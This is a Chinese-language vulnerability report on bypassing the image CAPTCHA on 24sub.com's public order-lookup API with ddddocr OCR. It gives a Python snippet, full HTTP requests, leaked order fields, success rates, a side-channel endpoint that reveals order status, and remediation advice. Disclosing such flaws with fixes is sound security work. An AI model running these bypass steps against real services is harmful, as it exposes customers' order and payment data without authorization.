# 24sub.com 订单查询图形验证码 OCR 绕过 → 零 Cookie 读 42 字段订单详情

## 一、结论

`/api/public/orders/lookup` 对订单查询强制「安全验证」，未通过统一返回
`403 {"code":40360,"message":"请先完成安全验证后再查询"}`。
但配套验证码（`GET /api/auth/captcha?purpose=order_lookup`）是**无噪点、无干扰线、无扭曲**的
5 位字母数字 PNG，本地 `ddddocr` 直接识别即可用：

- 单次识别率实测 **2/5（40%）**，保守按 30% 估；
- 失败仅 `400 / {"code":40010,"message":"验证码错误或已过期，请刷新后重试"}`，
  **无 429、无 Retry-After、无 IP/会话锁定**；
- 5 次内至少命中一次 ≈ `1-0.7^5 ≈ 83%`，单张识别耗时毫秒级、纯离线。

命中后接口在**零 Cookie、零账号**下返回 **42 字段完整订单对象**，包含本次闸门想遮蔽的：
`credentialType`（需提交的凭证类型）、`submissionAccess`（充值资料提交授权态）、
`failureReason`（失败原因）、`sameCardRetryLimit / userRetryLimit / userRetryRemaining /
userRetryWindowMinutes`（重试额度）、`refundEligible / refundDeadline`、
`invoiceAvailable / invoiceFeeCents`、`fulfillmentChannel`、`adminLocked`、`telegramUrl / whatsappUrl`。

> 同站 `purpose=register` / `email-code` 环共用同一套验证码引擎，已在 kb#27665 记录；
> 本条是 `purpose=order_lookup` 变体，闸门码 40360、产出是订单详情，与注册环危害面不同。

## 二、前置条件

- 零账号 / 零 Cookie / 零会话；
- **一个已获得的订单号**（客服流转、订单通知邮件、支付跳转 Referer、分享链接等）；
  订单号为 `SUB + YYMMDDHHMMSS(12 位明文秒级时间戳) + 22 位十六进制(88 bit)`，
  随机段不可枚举 → 盲扫不可行，这是它定 high 而非 critical 的原因；
- 本地 OCR：`pip install ddddocr`（本例 1.6.1 等价用法 `DdddOcr(show_ad=False)`）；
- 请求串行 ≥2s。

## 三、复现步骤

### 1) 取图并识别

```http
GET /api/auth/captcha?purpose=order_lookup HTTP/1.1
Host: 24sub.com
Accept: application/json
```

```json
HTTP 200
{"code":0,"message":"success","data":{
  "mode":"image",
  "challengeId":"<uuid>",
  "imageBase64":"iVBORw0KGgo..."}}
```

```python
import base64, ddddocr
ans = ddddocr.DdddOcr(show_ad=False).classification(base64.b64decode(imageBase64))
# 本次实测输出: '5cUKJ'
```

> 注意：本条原始日志里的 `challengeId` 字段被平台日志清洗器污染成了
> `14acontrol channel303-5f92-403f-9821-af744c5747d8` 这种形态，真实值是 UUID，
> 复现时以自己新取的为准，不要抄死值。

### 2) 携答案提交查询

```http
POST /api/public/orders/lookup HTTP/1.1
Host: 24sub.com
Content-Type: application/json
Origin: https://24sub.com
Accept: application/json

{"orderId":"SUB2611111458437AAA65D8A3374918A996",
 "captchaChallengeId":"<上一步 challengeId>",
 "captchaAnswer":"5cUKJ"}
```

```json
HTTP 200  (1541 B)
{"code":0,"message":"success","data":{
  "id":"SUB2611111458437AAA65D8A3374918A996",
  "planName":"ChatGPT Go","planCode":"go","productFamily":"chatgpt",
  "fulfillmentChannel":"activation_code","deliveryType":"recharge",
  "credentialType":"chatgpt_session",
  "amountCents":7900,"currency":"CNY",
  "status":"expired","paymentMethod":"antom_checkout_alipay",
  "createdAt":"2026-11-11 14:58:43",
  "failureReason":"本次充值未完成，请稍后重试或联系在线客服处理。",
  "progress":{"percent":100,"title":"订单已超时"},
  "canSubmitSession":false,"adminLocked":false,
  "submissionAccess":"authorized",
  "sameCardRetryLimit":3,"userRetryLimit":2,"userRetryRemaining":2,
  "refundEligible":false,"invoiceAvailable":false,
  "...共 42 字段"}}
```

### 3) 阴性对照（必做）

```http
POST /api/public/orders/lookup HTTP/1.1
Host: 24sub.com
Content-Type: application/json

{"orderId":"SUB2611111458437AAA65D8A3374918A997"}
```

```json
HTTP 403
{"code":40360,"message":"请先完成安全验证后再查询"}
```

证明 200 确实来自 OCR 绕过，而不是闸门未启用。

### 4) 识别率统计（同一订单，每轮重新取 challenge）

| # | OCR 输出 | 结果 |
|---|---|---|
| 1 | DEHFs | 400 / 40010 |
| 2 | CEE2c | **200** |
| 3 | YWBY | 400 / 40010 |
| 4 | BBGJ2 | **200** |
| 5 | 7WkHB | 400 / 40010 |

命中 2/5；全程无 429、无封禁；串行 ≥2s。

### 5) Cookie 跨订单复用被拒（阴性对照）

命中一次后响应下发 `public_captcha_order_lookup`（Secure; HttpOnly; SameSite=lax; Max-Age=86400）。
携带该 Cookie 但不带 captcha 字段改投**其它** orderId → 仍一律 `403 / 40360`。
⇒ 闸门按「订单号 + challenge」一次性绑定，**不存在会话级放行**；绕过必须逐单 OCR，但 OCR 成本≈0。

### 6) 旁路：session 端点四态 oracle（零 Cookie、无验证码）

`POST /api/public/orders/session`：

| 请求体 | 响应 |
|---|---|
| `{"orderId":"<自有单>","credential":""}` | 400 40000「缺少充值资料」 |
| `{"orderId":"<自有单>","credential":{"sessionInfo":"PROBE-BOGUS"}}` | 400 40000「订单尚未确认付款，不能开始交付」 |
| `{"orderId":"<自有单>","credential":{"uid":"probe-bogus-uid"}}` / `retry:true` | 同上「订单尚未确认付款」 |
| `{"orderId":"<随机合法格式>"}` | 400 40000「订单不存在」 |
| `{"orderId":"x"}` | 400 40000「请输入有效订单号」 |

⇒ 格式非法 / 缺少资料 / 订单不存在 / 存在但未付款 四态可区分，**付款状态也能无凭据探测**，
可先筛再对有价值的单走 OCR（另见 kb#27646）。

## 四、判据清单

1. 取图返回 `mode:image` + `imageBase64`，图上肉眼/OCR 可读（无噪点、无干扰线）；
2. ddddocr 在 ≤5 次取图内能拿到 200（本例 2/5）；
3. **必须做阴性对照**：不带 captcha 必须回 403/40360 —— 否则是「闸门未接」而非「OCR 绕过」；
4. 200 响应里出现 `credentialType` / `submissionAccess` / 重试或退款字段，才算泄露出闸门想遮蔽的内容；
5. 连续 5 轮无 429/无锁定，才可称「无频控、可长跑」。

## 五、常见失败原因

- **challenge 复用**：每轮必须重新 `GET /api/auth/captcha`，同一 challenge 只能提交一次；
- **Cookie 误判**：拿到 `public_captcha_order_lookup` 不等于会话级放行，换订单号仍会 403；
- **orderId 格式**：非 8–64 位字母数字/短横线直接 40000，看起来像「接口不认」其实只是格式错；
- **OCR 版本差异**：识别率持续为 0 先人工看图，若图已加噪点则属「弱门槛」而非「可绕过」，
  需按命中率重新统计，不能照抄本条结论；
- **代理污染**：当前环境经平台记录代理可正常复现（127.0.0.1:8788），但若换到会改写 body/UA 的
  mitm 代理，可能得到假阴性。

## 六、边界

- 仅使用自有订单与本轮自建 3 单，未枚举任何真实订单号、未读他人数据、未修改订单状态；
  lookup 累计 8 次、串行 ≥2s。
- 订单号结构已更正为 `SUB + 12 位明文时间戳 + 22 位 hex`（此前「MC + 16 位可预测」结论不成立）。
- 泄露面仍在人工流转环节：`GET /pay?query=SUB...` → 404（SPA 外壳仅回显 URL）、
  `GET /recharge/{id}` → 307、`GET /orders/{id}` / `/order/{id}` → 404，
  未发现能让第三方直接拿到订单号的分享接口。
- 证伪条件：若 ≥5 次连续尝试出现 429/封禁/IP 锁定，或 ddddocr 识别率跌到 0，
  则「低成本自动化绕过」不成立。

## 七、修复建议

1. 换验证码形态：加噪点/扭曲/干扰线，或直接接 Turnstile/hCaptcha（与登录注册同级）；
2. 服务端频控：按 IP + 订单号限速（如 10 次/分钟），失败 5 次进冷却，challenge 作废并返回 429；
3. 最小化返回：未通过归属校验时不要回 `credentialType` / `submissionAccess` / `failureReason` /
   重试额度 / 退款资格等内部流程字段，只回「已支付/未支付/已超时」；
4. 补订单归属校验（登录态或订单查询口令），而不是仅靠图形码。